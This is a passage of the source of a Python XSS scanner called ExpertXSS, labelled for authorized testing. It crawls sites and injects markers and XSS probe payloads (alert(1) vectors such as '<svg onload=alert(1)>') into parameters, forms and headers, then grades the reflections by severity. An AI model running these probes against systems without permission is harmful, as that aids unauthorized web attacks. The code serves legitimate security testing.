#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
ExpertXSS — Enhanced XSS & Reflection Scanner (v4.0)
Author: Sudo3rs
License: MIT

FOR AUTHORIZED TESTING ONLY. Use on systems you own or are explicitly permitted to test.

Highlights
- Interactive wizard mode (--wizard, or just run with no URL on a terminal)
- Real two-phase strategy: per-parameter reflection discovery → targeted payload tests
  on reflecting params only (use --full to test everything)
- Confirmed XSS heuristics: verifies the payload's breakout characters survive unescaped,
  then assigns a severity (High/Medium/Low/Info) and confidence (Firm/Tentative)
- Crawl mode: discover URLs & forms (respects robots.txt by default; can ignore)
- Form & parameter fuzzing with context-aware analysis (HTML/Attr/JS)
- Header injection tests: Referer, X-Forwarded-For, X-Api-Version, etc.
- Lightweight DOM-sink scan (source -> sink flow inside <script> blocks)
- Security headers audit: CSP, X-Content-Type-Options, Referrer-Policy, etc.
- Output: colored CLI summary + JSON/CSV + Markdown + self-contained HTML report
- Robust networking: proxy/SOCKS, retries, backoff, concurrency, rate limiting
- Verbosity control (-v/--debug/-q), graceful Ctrl-C with partial-result saving

Dependencies
    pip install requests beautifulsoup4 colorama tqdm lxml html5lib
    # For SOCKS proxy support: pip install requests[socks]

Examples
    python ExpertXSS.py --wizard
    python ExpertXSS.py -u "https://target.tld/search?q=test"
    python ExpertXSS.py --crawl -u https://target.tld --max-pages 200 --concurrency 10
    python ExpertXSS.py -u https://target.tld/login --method POST --data "user=demo&pass=demo" \
        --cookie "sid=abc123" --header "X-Client: audit" --encode url --output results.json --html report.html
    python ExpertXSS.py -u https://target.tld --proxy http://127.0.0.1:8080 --ignore-robots
"""

from __future__ import annotations
import argparse
import base64
import concurrent.futures
import csv
import hashlib
import html
import json
import logging
import os
import queue
import random
import re
import sys
import threading
import time
import urllib.parse
from dataclasses import dataclass, field, asdict
from typing import Dict, List, Optional, Tuple, Iterable, Set

import requests
from bs4 import BeautifulSoup
from colorama import Fore, Style, init as colorama_init
from tqdm import tqdm
from urllib import robotparser

# --------------------------------------------------------------------------------------
# Constants & Globals
# --------------------------------------------------------------------------------------
APP_NAME = "ExpertXSS"
APP_VERSION = "4.0"

XSS_PAYLOADS_URL = "https://raw.githubusercontent.com/payloadbox/xss-payload-list/refs/heads/master/Intruder/xss-payload-list.txt"
USER_AGENTS_URL  = "https://gist.githubusercontent.com/pzb/b4b6f57144aea7827ae4/raw/cf847b76a142955b1410c8bcef3aabe221a63db1/user-agents.txt"

XSS_PAYLOADS_FILE        = "xss_payloads.txt"
USER_AGENTS_FILE         = "user_agents.txt"
XSS_HEADER_CACHE_FILE    = "xss_header.cache"
UA_HEADER_CACHE_FILE     = "ua_header.cache"

DEFAULT_MARKER_PREFIX = "XSSX_"
_marker_prefix = DEFAULT_MARKER_PREFIX  # overridable via --marker-prefix

print_lock = threading.Lock()

# Verbosity levels
LVL_QUIET, LVL_NORMAL, LVL_VERBOSE, LVL_DEBUG = 0, 1, 2, 3
_verbosity = LVL_NORMAL
_use_color = True
_log_fh = None  # optional plain-text log file handle


def set_verbosity(level: int):
    global _verbosity
    _verbosity = level


def set_color(enabled: bool):
    global _use_color
    _use_color = enabled
    colorama_init(autoreset=True, strip=not enabled)


colorama_init(autoreset=True)

# --------------------------------------------------------------------------------------
# Logging / pretty output
# --------------------------------------------------------------------------------------

def _c(text: str, color: str) -> str:
    return f"{color}{text}{Style.RESET_ALL}" if _use_color else text


def _emit(msg: str, color: str, min_level: int = LVL_NORMAL, stream=None):
    if _verbosity >= min_level:
        with print_lock:
            print(_c(msg, color), file=stream or sys.stdout)
    if _log_fh:
        try:
            # strip ANSI for the log file
            with print_lock:
                _log_fh.write(re.sub(r"\x1b\[[0-9;]*m", "", msg) + "\n")
                _log_fh.flush()
        except Exception:
            pass


def log_info(msg: str):    _emit(msg, Fore.CYAN, LVL_NORMAL)
def log_ok(msg: str):      _emit(msg, Fore.GREEN, LVL_NORMAL)
def log_warn(msg: str):    _emit(msg, Fore.YELLOW, LVL_NORMAL, stream=sys.stderr)
def log_err(msg: str):     _emit(msg, Fore.RED, LVL_QUIET, stream=sys.stderr)
def log_verbose(msg: str): _emit(msg, Fore.BLUE, LVL_VERBOSE)
def log_debug(msg: str):   _emit("[debug] " + msg, Style.DIM + Fore.WHITE, LVL_DEBUG)


def dedupe_lines(text: str) -> List[str]:
    lines = [ln.strip() for ln in text.splitlines() if ln.strip()]
    return sorted(set(lines))


# --------------------------------------------------------------------------------------
# Utilities
# --------------------------------------------------------------------------------------

def banner() -> str:
    title = f"{APP_NAME} v{APP_VERSION}"
    lines = [
        "",
        _c("  ███████╗██╗  ██╗██████╗ ███████╗██████╗ ████████╗", Fore.MAGENTA),
        _c("  ██╔════╝╚██╗██╔╝██╔══██╗██╔════╝██╔══██╗╚══██╔══╝", Fore.MAGENTA),
        _c("  █████╗   ╚███╔╝ ██████╔╝█████╗  ██████╔╝   ██║   ", Fore.MAGENTA),
        _c("  ██╔══╝   ██╔██╗ ██╔═══╝ ██╔══╝  ██╔══██╗   ██║   ", Fore.MAGENTA),
        _c("  ███████╗██╔╝ ██╗██║     ███████╗██║  ██║   ██║   ", Fore.MAGENTA),
        _c("  ╚══════╝╚═╝  ╚═╝╚═╝     ╚══════╝╚═╝  ╚═╝   ╚═╝   ", Fore.MAGENTA),
        _c(f"        XSS & Reflection Scanner  ·  {title}  ·  by Sudo3rs", Fore.CYAN),
        _c("        For AUTHORIZED testing only.", Style.DIM + Fore.YELLOW),
        "",
    ]
    return "\n".join(lines)


def fetch_remote_file(url: str, local_file: str, header_cache_file: str) -> List[str]:
    """Conditional GET with ETag/Last-Modified caching; falls back to local copy."""
    headers = {}
    etag = last_modified = None

    if os.path.exists(header_cache_file):
        try:
            with open(header_cache_file, "r", encoding="utf-8", errors="ignore") as f:
                for line in f.read().splitlines():
                    if line.startswith("ETag:"):
                        etag = line.split("ETag:", 1)[1].strip()
                    elif line.startswith("Last-Modified:"):
                        last_modified = line.split("Last-Modified:", 1)[1].strip()
        except Exception:
            pass

    if etag:
        headers["If-None-Match"] = etag
    if last_modified:
        headers["If-Modified-Since"] = last_modified

    try:
        r = requests.get(url, headers=headers, timeout=12)
        if r.status_code == 304 and os.path.exists(local_file):
            log_verbose(f"[cache] {os.path.basename(local_file)} unchanged; using local copy")
            with open(local_file, "r", encoding="utf-8", errors="ignore") as f:
                return dedupe_lines(f.read())
        if r.status_code == 200:
            with open(local_file, "w", encoding="utf-8", errors="ignore") as f:
                f.write(r.text)
            with open(header_cache_file, "w", encoding="utf-8", errors="ignore") as f:
                if "ETag" in r.headers:
                    f.write(f"ETag:{r.headers['ETag']}\n")
                if "Last-Modified" in r.headers:
                    f.write(f"Last-Modified:{r.headers['Last-Modified']}\n")
            return dedupe_lines(r.text)
        log_warn(f"[cache] Failed to fetch {url} (HTTP {r.status_code}). Falling back...")
    except requests.RequestException as e:
        log_warn(f"[cache] Error fetching {url}: {e}. Falling back...")

    if os.path.exists(local_file):
        with open(local_file, "r", encoding="utf-8", errors="ignore") as f:
            return dedupe_lines(f.read())
    return []


# A compact, high-signal built-in payload set used when no network/file is available.
BUILTIN_PAYLOADS = [
    '<svg onload=alert(1)>',
    '<img src=x onerror=alert(1)>',
    '"><svg onload=alert(1)>',
    "'><svg onload=alert(1)>",
    '</script><svg onload=alert(1)>',
    '";alert(1);//',
    "';alert(1);//",
    "' onmouseover=alert(1) x='",
    '" onmouseover=alert(1) x="',
    '<a href="javascript:alert(1)">x</a>',
    '<details open ontoggle=alert(1)>',
    '<body onload=alert(1)>',
    'javascript:alert(1)',
    '<script>alert(1)</script>',
]


def get_xss_payloads(custom_file: Optional[str] = None) -> List[str]:
    if custom_file:
        try:
            with open(custom_file, "r", encoding="utf-8", errors="ignore") as f:
                payloads = dedupe_lines(f.read())
            log_info(f"[payloads] Loaded {len(payloads)} payloads from {custom_file}")
            return payloads
        except Exception as e:
            log_err(f"[-] Failed to load payload file: {e}")
            sys.exit(1)
    payloads = fetch_remote_file(XSS_PAYLOADS_URL, XSS_PAYLOADS_FILE, XSS_HEADER_CACHE_FILE)
    if not payloads:
        log_warn("[payloads] Remote/local unavailable; using built-in payload set")
        payloads = list(BUILTIN_PAYLOADS)
    log_info(f"[payloads] {len(payloads)} payloads ready")
    return payloads


def get_user_agents() -> List[str]:
    uas = fetch_remote_file(USER_AGENTS_URL, USER_AGENTS_FILE, UA_HEADER_CACHE_FILE)
    return uas or ["Mozilla/5.0 (compatible; ExpertXSS/4.0)"]


def random_ua(uas: List[str]) -> str:
    return random.choice(uas) if uas else "Mozilla/5.0 (compatible; ExpertXSS/4.0)"


def encode_payload(payload: str, mode: Optional[str]) -> str:
    if not mode:
        return payload
    if mode == "url":
        return urllib.parse.quote(payload, safe="")
    if mode == "base64":
        return base64.b64encode(payload.encode()).decode()
    if mode == "double-url":
        return urllib.parse.quote(urllib.parse.quote(payload, safe=""), safe="")
    if mode == "html":
        return html.escape(payload)
    return payload


def marker_token() -> str:
    rnd = hashlib.sha1(os.urandom(16)).hexdigest()[:8]
    return f"{_marker_prefix}{rnd}"


def normalize_url(url: str) -> str:
    """Add a scheme if the user omitted it (wizard/CLI convenience)."""
    url = url.strip()
    if url and not re.match(r"^[a-zA-Z][a-zA-Z0-9+.-]*://", url):
        url = "https://" + url
    return url


def strip_query(url: str) -> str:
    """Drop the query/fragment so injected GET params fully replace the originals."""
    parts = urllib.parse.urlsplit(url)
    return urllib.parse.urlunsplit((parts.scheme, parts.netloc, parts.path, "", ""))


def trim(s: str, n: int) -> str:
    s = s.replace("\n", " ").replace("\r", " ")
    return s if len(s) <= n else s[: n - 1] + "…"


# --------------------------------------------------------------------------------------
# Networking & Session
# --------------------------------------------------------------------------------------

class SessionManager:
    def __init__(self, proxies: Optional[Dict[str, str]], cookies: Optional[str], headers: List[str], uas: List[str],
                 timeout: float, rate: float, retries: int, backoff: float):
        self.session = requests.Session()
        self.proxies = proxies
        self.uas = uas
        self.timeout = timeout
        self.rate = rate
        self.retries = retries
        self.backoff = backoff
        self.last_request = 0.0
        self._rate_lock = threading.Lock()

        self.session.headers.update({
            "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8",
            "Accept-Language": "en-US,en;q=0.9",
            "User-Agent": random_ua(self.uas),
        })

        for h in headers or []:
            if ":" in h:
                k, v = h.split(":", 1)
                self.session.headers[k.strip()] = v.strip()

        if cookies:
            self.session.headers["Cookie"] = cookies

        if proxies:
            self.session.proxies.update(proxies)

    def _respect_rate(self):
        if self.rate <= 0:
            return
        with self._rate_lock:
            elapsed = time.time() - self.last_request
            delay = max(0.0, (1.0 / self.rate) - elapsed)
            if delay > 0:
                time.sleep(delay)
            self.last_request = time.time()

    def _do(self, method: str, url: str, **kwargs) -> requests.Response:
        # rotate UA per request without mutating shared session state (thread-safe)
        req_headers = dict(kwargs.pop("headers", None) or {})
        req_headers.setdefault("User-Agent", random_ua(self.uas))
        kwargs["headers"] = req_headers

        self._respect_rate()
        last_exc: Optional[Exception] = None
        for attempt in range(1, self.retries + 1):
            try:
                r = self.session.request(method, url, timeout=self.timeout, **kwargs)
                return r
            except requests.RequestException as e:
                last_exc = e
                log_debug(f"{method} {url} attempt {attempt}/{self.retries} failed: {e}")
                if attempt == self.retries:
                    raise
                time.sleep(self.backoff * attempt)
        raise last_exc or RuntimeError("unreachable")

    def get(self, url: str, **kwargs) -> requests.Response:
        return self._do("GET", url, **kwargs)

    def post(self, url: str, **kwargs) -> requests.Response:
        return self._do("POST", url, **kwargs)


# --------------------------------------------------------------------------------------
# Findings, severity & analysis
# --------------------------------------------------------------------------------------

SEVERITY_ORDER = {"High": 3, "Medium": 2, "Low": 1, "Info": 0}
SEVERITY_COLOR = {
    "High": Fore.RED + Style.BRIGHT,
    "Medium": Fore.YELLOW + Style.BRIGHT,
    "Low": Fore.CYAN,
    "Info": Style.DIM + Fore.WHITE,
}


@dataclass
class Finding:
    url: str
    method: str
    location: str   # query|body|form|header|dom
    param: str
    context: str    # HTML|Attr|JS|Unknown
    reflected: str  # raw|html|url|double-url|none
    marker: str
    payload: Optional[str]
    evidence: str
    status: int
    severity: str = "Info"
    confidence: str = "Tentative"
    note: str = ""
    security_headers: Dict[str, str] = field(default_factory=dict)

    def key(self) -> Tuple:
        return (self.url, self.method, self.location, self.param, self.payload, self.reflected, self.note)


SECURITY_HEADERS = [
    "Content-Security-Policy",
    "X-Content-Type-Options",
    "Referrer-Policy",
    "X-Frame-Options",
    "Permissions-Policy",
    "Cross-Origin-Opener-Policy",
    "Cross-Origin-Resource-Policy",
]


def audit_security_headers(resp: requests.Response) -> Dict[str, str]:
    return {h: resp.headers.get(h, "(missing)") for h in SECURITY_HEADERS}


def detect_context(html_text: str, idx: int) -> str:
    """Primitive surrounding-context classification at the reflection point."""
    left = max(0, idx - 250)
    segment = html_text[left:idx]
    seg_l = segment.lower()
    # Inside a <script> block?
    last_open = seg_l.rfind("<script")
    last_close = seg_l.rfind("</script>")
    if last_open != -1 and last_open > last_close:
        return "JS"
    # Inside an attribute value (unbalanced quote in the current tag)?
    last_tag = segment.rfind("<")
    last_gt = segment.rfind(">")
    if last_tag > last_gt:  # we are inside a tag
        tag_frag = segment[last_tag:]
        if tag_frag.count('"') % 2 == 1 or tag_frag.count("'") % 2 == 1:
            return "Attr"
        return "Attr"
    return "HTML"


def reflection_style(resp_text: str, token: str) -> Tuple[str, int]:
    """Returns (style, index) where style in {raw, html, url, double-url, none}."""
    idx = resp_text.find(token)
    if idx != -1:
        return ("raw", idx)
    idx = resp_text.find(html.escape(token))
    if idx != -1:
        return ("html", idx)
    url1 = urllib.parse.quote(token, safe="")
    idx = resp_text.find(url1)
    if idx != -1:
        return ("url", idx)
    idx = resp_text.find(urllib.parse.quote(url1, safe=""))
    if idx != -1:
        return ("double-url", idx)
    return ("none", -1)


# Characters that allow breaking out of a context into script execution.
BREAKOUT_CHARS = ['<', '>', '"', "'", '`']


def classify_payload(resp_text: str, token: str, payload: str, context: str, style: str) -> Tuple[str, str, str]:
    """Decide (severity, confidence, note) for a payload reflection.

    Strong signal: the full wrapped payload (token+payload+token) appears verbatim,
    meaning the dangerous characters were NOT neutralised by the application.
    """
    full = f"{token}{payload}{token}"
    if full in resp_text:
        survived = [ch for ch in BREAKOUT_CHARS if ch in payload and ch in full]
        if survived and context in ("HTML", "Attr", "JS"):
            return ("High", "Firm",
                    f"Payload reflected unescaped in {context} context; breakout chars survived: {''.join(survived)}")
        return ("Medium", "Firm", "Payload reflected verbatim but with limited breakout potential")
    # Only the marker came back -> reflection exists but payload was altered/filtered
    if style == "raw":
        return ("Low", "Tentative", "Marker reflected raw but payload was modified/filtered")
    return ("Info", "Tentative", f"Marker reflected as '{style}' (encoded/filtered)")


# --------------------------------------------------------------------------------------
# DOM-sink scanning (lightweight source -> sink heuristic)
# --------------------------------------------------------------------------------------

DOM_SOURCES = [
    "location.hash", "location.search", "location.href", "location.pathname",
    "document.URL", "document.documentURI", "document.referrer", "document.cookie",
    "window.name", "localStorage", "sessionStorage", "URLSearchParams",
]
DOM_SINKS = [
    "innerHTML", "outerHTML", "insertAdjacentHTML", "document.write", "document.writeln",
    "eval(", "setTimeout(", "setInterval(", "Function(", "execScript", ".src=",
    "$(", ".html(", ".append(", ".after(", ".before(", "location.assign", "location.replace",
]


def dom_scan(html_text: str, url: str, status: int) -> List[Finding]:
    """Flag <script> blocks where a tainted source feeds a dangerous sink."""
    findings: List[Finding] = []
    try:
        soup = BeautifulSoup(html_text, "lxml")
    except Exception:
        soup = BeautifulSoup(html_text, "html.parser")
    for script in soup.find_all("script"):
        code = script.string or script.get_text() or ""
        if not code:
            continue
        sources = [s for s in DOM_SOURCES if s in code]
        sinks = [s for s in DOM_SINKS if s in code]
        if sources and sinks:
            evidence = trim(code.strip(), 240)
            findings.append(Finding(
                url=url, method="GET", location="dom", param=",".join(sources[:3]),
                context="JS", reflected="n/a", marker="", payload=None,
                evidence=evidence, status=status, severity="Low", confidence="Tentative",
                note=f"Potential DOM XSS: source({', '.join(sources[:3])}) -> sink({', '.join(sinks[:3])})",
            ))
    return findings


# --------------------------------------------------------------------------------------
# Crawler & Target discovery
# --------------------------------------------------------------------------------------

@dataclass
class Target:
    url: str
    method: str
    params: Dict[str, str]
    location: str  # query|body|form
    form_meta: Optional[Dict[str, str]] = None
    reflecting_params: List[str] = field(default_factory=list)


class Crawler:
    def __init__(self, base_url: str, session: SessionManager, respect_robots: bool, max_pages: int, max_depth: int,
                 allow_external: bool, dom: bool = True):
        self.base_url = base_url.rstrip('/')
        self.session = session
        self.parsed_base = urllib.parse.urlparse(self.base_url)
        self.respect_robots = respect_robots
        self.max_pages = max_pages
        self.max_depth = max_depth
        self.allow_external = allow_external
        self.dom = dom

        self.visited: Set[str] = set()
        self.targets: List[Target] = []
        self.dom_findings: List[Finding] = []
        self.rp = robotparser.RobotFileParser()
        self._init_robots()

    def _init_robots(self):
        if not self.respect_robots:
            return
        robots_url = urllib.parse.urljoin(self.base_url + '/', 'robots.txt')
        try:
            self.rp.set_url(robots_url)
            self.rp.read()
        except Exception:
            pass

    def allowed(self, url: str) -> bool:
        if not self.respect_robots:
            return True
        try:
            return self.rp.can_fetch("*", url)
        except Exception:
            return True

    def same_scope(self, url: str) -> bool:
        if self.allow_external:
            return True
        return urllib.parse.urlparse(url).netloc == self.parsed_base.netloc

    def normalize(self, url: str, base: str) -> Optional[str]:
        try:
            if url.startswith('javascript:') or url.startswith('mailto:') or url.startswith('#'):
                return None
            u = urllib.parse.urljoin(base, url)
            if urllib.parse.urlparse(u).scheme not in ("http", "https"):
                return None
            return urllib.parse.urldefrag(u)[0]
        except Exception:
            return None

    def enqueue_params(self, url: str):
        p = urllib.parse.urlparse(url)
        q = urllib.parse.parse_qs(p.query, keep_blank_values=True)
        if q:
            params = {k: (v[0] if v else "") for k, v in q.items()}
            self.targets.append(Target(url=url, method="GET", params=params, location="query"))

    def discover_forms(self, url: str, html_text: str):
        try:
            soup = BeautifulSoup(html_text, "lxml")
        except Exception:
            soup = BeautifulSoup(html_text, "html.parser")
        for form in soup.find_all("form"):
            method = (form.get("method") or "get").upper()
            action = form.get("action") or url
            form_url = urllib.parse.urljoin(url, action)
            inputs = {}
            # preserve params embedded in a GET form's action query string
            for k, v in urllib.parse.parse_qs(urllib.parse.urlsplit(form_url).query,
                                              keep_blank_values=True).items():
                inputs[k] = v[0] if v else ""
            for inp in form.find_all(["input", "textarea", "select"]):
                name = inp.get("name")
                if not name:
                    continue
                inputs[name] = inp.get("value", "")
            if inputs:
                self.targets.append(Target(url=form_url, method=method, params=inputs, location="form",
                                           form_meta={"action": action, "method": method}))

    def crawl(self) -> List[Target]:
        q: queue.Queue = queue.Queue()
        q.put((self.base_url, 0))
        self.visited.add(self.base_url)

        pages = 0
        pbar = tqdm(total=self.max_pages, desc="Crawl", unit="page", disable=_verbosity < LVL_NORMAL)
        while not q.empty() and pages < self.max_pages:
            url, depth = q.get()
            try:
                if not self.allowed(url):
                    log_verbose(f"[robots] Skipping disallowed URL: {url}")
                    continue
                resp = self.session.get(url)
                pages += 1
                pbar.update(1)
                text = resp.text
                self.enqueue_params(url)
                self.discover_forms(url, text)
                if self.dom:
                    self.dom_findings.extend(dom_scan(text, url, resp.status_code))

                if depth < self.max_depth:
                    try:
                        soup = BeautifulSoup(text, "lxml")
                    except Exception:
                        soup = BeautifulSoup(text, "html.parser")
                    for a in soup.find_all("a", href=True):
                        u2 = self.normalize(a["href"], url)
                        if not u2 or not self.same_scope(u2) or u2 in self.visited:
                            continue
                        self.visited.add(u2)
                        q.put((u2, depth + 1))
            except requests.RequestException as e:
                log_verbose(f"[crawl] {url} failed: {e}")
                continue
        pbar.close()
        log_info(f"[crawl] Visited {pages} page(s); discovered {len(self.targets)} target(s)")
        return self.targets


# --------------------------------------------------------------------------------------
# Scanner
# --------------------------------------------------------------------------------------

HEADER_INJECTION_CANDIDATES = [
    "Referer",
    "X-Forwarded-For",
    "X-Api-Version",
    "X-Request-ID",
    "X-Origin",
]


class Scanner:
    def __init__(self, session: SessionManager, encode_mode: Optional[str], delay: float, dom: bool = True):
        self.session = session
        self.encode_mode = encode_mode
        self.delay = delay
        self.dom = dom

    def _request(self, url, method, params, headers=None):
        if self.delay > 0:
            time.sleep(self.delay)
        if method == "GET":
            # strip any existing query so our params dict is authoritative (no duplicates)
            return self.session.get(strip_query(url), params=params, headers=headers)
        return self.session.post(url, data=params, headers=headers)

    # ---------------- Reflection phase (per-parameter) -----------------
    def discover(self, t: Target) -> List[Finding]:
        """Inject a unique marker into each parameter separately to learn which reflect.
        Also performs a one-time DOM-sink scan on the first response for this target.
        """
        findings: List[Finding] = []
        param_names = list(t.params.keys()) or ["_"]
        first_response = True
        for pname in param_names:
            token = marker_token()
            inj = dict(t.params)
            inj[pname] = token if pname != "_" else token
            if not t.params:
                inj = {"_": token}
            try:
                r = self._request(t.url, t.method, inj)
            except requests.RequestException as e:
                log_verbose(f"[reflect] {t.method} {t.url} failed: {e}")
                continue

            if first_response and self.dom:
                findings.extend(dom_scan(r.text, r.url, r.status_code))
                first_response = False

            style, idx = reflection_style(r.text, token)
            if style == "none":
                continue
            ctx = detect_context(r.text, idx)
            snippet = r.text[max(0, idx - 80): idx + 80]
            sev = "Low" if style == "raw" else "Info"
            t.reflecting_params.append(pname)
            findings.append(Finding(
                url=r.url, method=t.method, location=t.location, param=pname, context=ctx,
                reflected=style, marker=token, payload=None, evidence=snippet, status=r.status_code,
                severity=sev, confidence="Firm",
                note=f"Input reflects ({style}) in {ctx} context",
                security_headers=audit_security_headers(r),
            ))
            log_verbose(f"[reflect] {t.method} {t.location}:{pname} reflects ({style}/{ctx}) @ {trim(r.url, 70)}")
        return findings

    # ---------------- Payload phase -----------------
    def test_payload(self, url: str, method: str, param_name: str, baseline_params: Dict[str, str],
                     location: str, payload: str) -> Optional[Finding]:
        token = marker_token()
        injected = f"{token}{payload}{token}"
        params = dict(baseline_params)
        params[param_name if param_name != "_" else "_"] = encode_payload(injected, self.encode_mode)
        if not baseline_params and param_name == "_":
            params = {"_": encode_payload(injected, self.encode_mode)}

        try:
            r = self._request(url, method, params)
        except requests.RequestException as e:
            log_debug(f"[xss] {method} {url} payload error: {e}")
            return None

        style, idx = reflection_style(r.text, token)
        if style == "none":
            return None
        ctx = detect_context(r.text, idx)
        snippet = r.text[max(0, idx - 90): idx + 110]
        severity, confidence, note = classify_payload(r.text, token, payload, ctx, style)
        return Finding(
            url=r.url, method=method, location=location, param=param_name, context=ctx, reflected=style,
            marker=token, payload=payload, evidence=snippet, status=r.status_code,
            severity=severity, confidence=confidence, note=note,
            security_headers=audit_security_headers(r),
        )

    def header_injection(self, url: str, method: str, params: Dict[str, str]) -> List[Finding]:
        finds: List[Finding] = []
        for h in HEADER_INJECTION_CANDIDATES:
            token = marker_token()
            try:
                r = self._request(url, method, params, headers={h: token})
            except requests.RequestException:
                continue
            style, idx = reflection_style(r.text, token)
            if style == "none":
                continue
            ctx = detect_context(r.text, idx)
            snippet = r.text[max(0, idx - 80): idx + 80]
            sev = "Medium" if style == "raw" else "Info"
            finds.append(Finding(
                url=r.url, method=method, location="header", param=h, context=ctx, reflected=style,
                marker=token, payload=None, evidence=snippet, status=r.status_code,
                severity=sev, confidence="Firm",
                note=f"Header '{h}' reflected ({style}) in {ctx} context",
                security_headers=audit_security_headers(r),
            ))
        return finds


# --------------------------------------------------------------------------------------
# Reporting
# --------------------------------------------------------------------------------------

class Reporter:
    def __init__(self, meta: Optional[Dict] = None):
        self.findings: List[Finding] = []
        self._seen: Set[Tuple] = set()
        self.meta = meta or {}

    def add(self, f: Optional[Finding]) -> bool:
        if not f:
            return False
        k = f.key()
        if k in self._seen:
            return False
        self._seen.add(k)
        self.findings.append(f)
        return True

    def extend(self, fs: Iterable[Finding]):
        for f in fs:
            self.add(f)

    def sorted_findings(self) -> List[Finding]:
        return sorted(self.findings, key=lambda x: (-SEVERITY_ORDER.get(x.severity, 0), x.location, x.url))

    def counts(self) -> Dict[str, int]:
        out = {"High": 0, "Medium": 0, "Low": 0, "Info": 0}
        for f in self.findings:
            out[f.severity] = out.get(f.severity, 0) + 1
        return out

    # ---------- machine-readable ----------
    def to_json(self, path: str):
        doc = {"meta": self.meta, "summary": self.counts(),
               "findings": [asdict(x) for x in self.sorted_findings()]}
        with open(path, 'w', encoding='utf-8') as f:
            json.dump(doc, f, indent=2)
        log_ok(f"[+] JSON saved → {path}")

    def to_csv(self, path: str):
        cols = ['severity', 'confidence', 'method', 'location', 'param', 'context', 'reflected',
                'status', 'payload', 'note', 'url', 'marker', 'evidence', 'security_headers']
        with open(path, 'w', newline='', encoding='utf-8') as f:
            w = csv.DictWriter(f, fieldnames=cols)
            w.writeheader()
            for row in self.sorted_findings():
                d = asdict(row)
                d['security_headers'] = json.dumps(d.get('security_headers', {}))
                w.writerow({c: d.get(c, "") for c in cols})
        log_ok(f"[+] CSV saved → {path}")

    def to_md(self, path: str):
        c = self.counts()
        lines = [
            f"# {APP_NAME} v{APP_VERSION} — Scan Report", "",
            f"- **Target:** {self.meta.get('target', 'n/a')}",
            f"- **Generated:** {time.ctime()}",
            f"- **Targets scanned:** {self.meta.get('targets', 'n/a')}",
            "",
            "## Summary", "",
            f"| High | Medium | Low | Info | Total |",
            f"|------|--------|-----|------|-------|",
            f"| {c['High']} | {c['Medium']} | {c['Low']} | {c['Info']} | {len(self.findings)} |",
            "", "## Findings", "",
        ]
        if not self.findings:
            lines.append("_No reflections / XSS indicators found._")
        for i, f in enumerate(self.sorted_findings(), 1):
            lines += [
                f"### {i}. [{f.severity}/{f.confidence}] {f.method} {f.location}:{f.param}", "",
                f"- **URL:** {f.url}",
                f"- **Context:** {f.context} · **Reflected:** {f.reflected} · **Status:** {f.status}",
                f"- **Payload:** `{f.payload or '—'}`",
                f"- **Note:** {f.note}",
                "", "```", trim(f.evidence, 400), "```", "",
            ]
        with open(path, 'w', encoding='utf-8') as f:
            f.write("\n".join(lines))
        log_ok(f"[+] Markdown report saved → {path}")

    # ---------- HTML (self-contained) ----------
    def to_html(self, path: str):
        c = self.counts()
        css = """
<style>
:root{--bg:#0b1020;--panel:#11162a;--line:#2a3354;--txt:#e8eaf6;--muted:#9aa3c7}
*{box-sizing:border-box}
body{font-family:system-ui,-apple-system,Segoe UI,Roboto,Ubuntu,sans-serif;line-height:1.45;margin:0;padding:28px;background:var(--bg);color:var(--txt)}
h1{margin:0 0 4px}.sub{color:var(--muted);margin:0 0 18px}
.cards{display:flex;gap:12px;flex-wrap:wrap;margin:0 0 18px}
.card{flex:1;min-width:120px;background:var(--panel);border:1px solid var(--line);border-radius:12px;padding:14px 16px}
.card .n{font-size:28px;font-weight:700}.card .l{color:var(--muted);font-size:13px;text-transform:uppercase;letter-spacing:.06em}
.bar{height:6px;border-radius:6px;margin-top:8px}
.controls{margin:0 0 14px;display:flex;gap:10px;flex-wrap:wrap}
input[type=text],select{background:#0a0f1e;color:var(--txt);border:1px solid var(--line);border-radius:8px;padding:9px 12px;font-size:14px}
input[type=text]{flex:1;min-width:240px}
table{width:100%;border-collapse:collapse;background:var(--panel);border-radius:12px;overflow:hidden}
th,td{border-bottom:1px solid var(--line);padding:9px 11px;text-align:left;vertical-align:top;font-size:14px}
th{background:#1a2238;position:sticky;top:0;cursor:default}
tr.detail td{background:#0c1226}
code,pre{background:#0a0f1e;padding:2px 5px;border-radius:5px;font-size:12.5px}
pre{white-space:pre-wrap;word-break:break-word;padding:10px}
.badge{display:inline-block;padding:2px 9px;border-radius:999px;font-size:12px;font-weight:700}
.High{background:#3a0d12;color:#ff6b81;border:1px solid #ff6b81}
.Medium{background:#3a2e0d;color:#ffd166;border:1px solid #ffd166}
.Low{background:#0d2a3a;color:#5bc0eb;border:1px solid #5bc0eb}
.Info{background:#1c2238;color:#9aa3c7;border:1px solid #4a5680}
a{color:#7aa2ff;word-break:break-all}
details summary{cursor:pointer;color:var(--muted)}
.foot{color:var(--muted);margin-top:18px;font-size:12px}
</style>
"""
        script = """
<script>
function applyFilter(){
  var q=document.getElementById('q').value.toLowerCase();
  var sev=document.getElementById('sev').value;
  document.querySelectorAll('tr.row').forEach(function(r){
    var t=r.getAttribute('data-text');var s=r.getAttribute('data-sev');
    var show=(q===''||t.indexOf(q)>-1)&&(sev===''||s===sev);
    r.style.display=show?'':'none';
    var d=r.nextElementSibling;
    if(d&&d.classList.contains('detail'))d.style.display=show?'':'none';
  });
}
</script>
"""
        rows = []
        for i, f in enumerate(self.sorted_findings(), 1):
            sec = "".join(f"<div><b>{html.escape(k)}:</b> {html.escape(v)}</div>"
                          for k, v in (f.security_headers or {}).items())
            text_blob = html.escape(" ".join([f.url, f.param, f.payload or "", f.note, f.location, f.context]).lower())
            rows.append(f"""
<tr class="row" data-sev="{f.severity}" data-text="{text_blob}">
  <td>{i}</td>
  <td><span class="badge {f.severity}">{f.severity}</span></td>
  <td>{html.escape(f.confidence)}</td>
  <td>{html.escape(f.method)}</td>
  <td>{html.escape(f.location)}</td>
  <td>{html.escape(f.param)}</td>
  <td>{html.escape(f.context)}</td>
  <td>{html.escape(f.reflected)}</td>
  <td>{f.status}</td>
  <td><code>{html.escape(trim(f.payload or '—', 60))}</code></td>
</tr>
<tr class="detail">
  <td colspan="10">
    <div><b>URL:</b> <a href="{html.escape(f.url)}" target="_blank" rel="noopener">{html.escape(f.url)}</a></div>
    <div><b>Note:</b> {html.escape(f.note)}</div>
    <details open><summary>Evidence</summary><pre>{html.escape(f.evidence)}</pre></details>
    {f'<details><summary>Response security headers</summary>{sec}</details>' if sec else ''}
  </td>
</tr>""")

        def bar(color):
            return f"<div class='bar' style='background:{color}'></div>"

